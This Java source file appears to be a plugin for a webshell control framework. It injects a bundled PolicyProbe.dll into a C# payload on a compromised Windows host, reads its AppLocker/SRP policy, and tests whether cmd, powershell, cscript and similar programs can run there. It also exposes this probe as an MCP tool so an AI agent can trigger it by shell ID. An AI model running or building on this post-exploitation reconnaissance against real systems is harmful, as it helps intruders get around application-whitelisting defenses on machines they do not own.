package shells.plugins.csharp;

import core.Encoding;
import core.annotation.McpParam;
import core.annotation.McpTool;
import core.annotation.PluginAnnotation;
import core.imp.Payload;
import core.imp.Plugin;
import core.shell.ShellEntity;
import core.ui.component.RTextArea;
import core.ui.component.dialog.GOptionPane;
import java.awt.BorderLayout;
import java.awt.FlowLayout;
import java.awt.event.ActionEvent;
import java.io.InputStream;
import java.util.Map;
import javax.swing.JButton;
import javax.swing.JPanel;
import org.fife.ui.rtextarea.RTextScrollPane;
import util.Log;
import util.automaticBindClick;
import util.functions;
import util.http.ReqParameter;

/**
 * AppLocker / SRP 探测插件（C# 载荷）。
 *
 * 目标端 PolicyProbe.dll 在宿主进程内运行，只读注册表策略 + 逐个尝试启动候选程序，
 * 不依赖被策略阻断的 CreateProcess 来完成探测本身。
 */
@PluginAnnotation(
        payloadName = "CSharpDynamicPayload",
        Name = "PolicyProbe",
        DisplayName = "策略探测(AppLocker/SRP)"
)
public class PolicyProbe implements Plugin {

    private static final String CLASS_NAME = "PolicyProbe.Run";

    private final JPanel panel = new JPanel(new BorderLayout());
    private final JButton runButton = new JButton("探测");
    private final RTextArea resultTextArea = new RTextArea();

    private boolean loadState;
    private ShellEntity shellEntity;
    private Payload payload;
    private Encoding encoding;

    public PolicyProbe() {
        JPanel top = new JPanel(new FlowLayout(FlowLayout.LEFT, 6, 4));
        top.add(this.runButton);
        RTextScrollPane scroll = new RTextScrollPane(this.resultTextArea, true);
        scroll.setLineNumbersEnabled(false);
        this.resultTextArea.setEditable(false);
        this.panel.add(top, BorderLayout.NORTH);
        this.panel.add(scroll, BorderLayout.CENTER);
    }

    public void init(ShellEntity shellEntity) {
        this.shellEntity = shellEntity;
        this.payload = shellEntity.getPayloadModule();
        this.encoding = Encoding.getEncoding(shellEntity);
        automaticBindClick.bindJButtonClick(this, this);
    }

    public JPanel getView() {
        return this.panel;
    }

    private boolean load() {
        if (this.loadState) {
            return true;
        }
        try {
            InputStream in = getClass().getResourceAsStream("assets/PolicyProbe.dll");
            byte[] dll = functions.readInputStream(in);
            in.close();
            this.loadState = this.payload.include(CLASS_NAME, dll);
        } catch (Throwable t) {
            Log.error(t);
            this.loadState = false;
        }
        return this.loadState;
    }

    private String probe() {
        if (!load()) {
            return "加载 PolicyProbe.dll 失败";
        }
        byte[] result = this.payload.evalFunc(CLASS_NAME, "run",
                ReqParameter.createInvokeMethodReqParameter());
        return this.encoding.Decoding(result);
    }

    private void runButtonClick(ActionEvent e) {
        try {
            this.resultTextArea.setText(probe());
        } catch (Throwable t) {
            Log.error(t);
            GOptionPane.showMessageDialog(this.panel, String.valueOf(t));
        }
    }

    @McpTool(name = "run",
            desc = "探测目标 AppLocker/SRP 策略，并逐个测试 cmd/powershell/cscript 等是否可执行（目标端进程内运行）",
            params = {@McpParam(name = "shellId", required = true, desc = "Shell ID")})
    public String mcpRun(Map<String, Object> args) {
        try {
            return probe();
        } catch (Throwable t) {
            return "执行失败: " + t;
        }
    }
}
